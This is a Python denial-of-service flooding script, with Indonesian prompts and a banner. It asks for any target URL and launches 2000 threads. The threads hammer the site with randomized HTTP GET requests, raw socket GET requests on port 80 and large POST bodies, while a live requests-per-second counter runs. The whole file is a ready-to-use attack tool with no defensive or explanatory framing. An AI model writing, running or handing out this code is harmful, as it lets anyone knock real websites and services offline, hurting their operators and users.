 import os, sys, socket, threading, time, random, ssl, urllib.request, urllib.error

os.system('clear')
print("█▀▀ █▀▀ █▀▀   █▀█ ▄▀█ █▀▀ █▀▀ █▀█")
print("█▄█ ██▄ █▄█   █▀▄ █▀█ █▄▄ ██▄ █▀▄\n")

# Input URL
url = input("[+] Masukkan URL target: ").strip()
if not url.startswith(('http://', 'https://')):
    url = 'https://' + url

# Ekstrak domain
domain = url.split('//')[1].split('/')[0]
try:
    ip = socket.gethostbyname(domain)
except:
    ip = domain

print(f"[+] Target: {domain}")
print(f"[+] IP: {ip}")
print("[+] Starting attack...\n")

req_count = 0
stop = False

# User agents
agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15"
]

# Attack function
def attack():
    global req_count
    while not stop:
        try:
            # Method 1: HTTP Flood
            req = urllib.request.Request(
                url + f"?rnd={random.randint(1,999999)}",
                headers={'User-Agent': random.choice(agents)}
            )
            urllib.request.urlopen(req, timeout=2)
            req_count += 1
            
            # Method 2: Socket flood
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((ip, 80))
            s.send(f"GET / HTTP/1.1\r\nHost: {domain}\r\n\r\n".encode())
            s.close()
            req_count += 1
            
            # Method 3: POST data
            if random.random() > 0.8:
                data = f"data={'x'*10000}".encode()
                req = urllib.request.Request(
                    url,
                    data=data,
                    headers={'Content-Type': 'application/x-www-form-urlencoded'}
                )
                urllib.request.urlopen(req, timeout=1)
                req_count += 1
                
        except:
            continue

# Start 2000 threads
for i in range(2000):
    threading.Thread(target=attack, daemon=True).start()
    if i % 100 == 0:
        print(f"[+] Thread {i}/2000 started")

print("\n[+] Attack running...")
print("[+] Press Ctrl+C to stop\n")

# Monitor
start = time.time()
try:
    while True:
        elapsed = time.time() - start
        print(f"\r[+] Requests: {req_count} | RPS: {int(req_count/elapsed) if elapsed>0 else 0} | Time: {int(elapsed)}s", end='')
        time.sleep(0.5)
except KeyboardInterrupt:
    stop = True
    print(f"\n\n[+] Stopped")
    print(f"[+] Total requests: {req_count}")
    print(f"[+] Total time: {int(elapsed)}s")
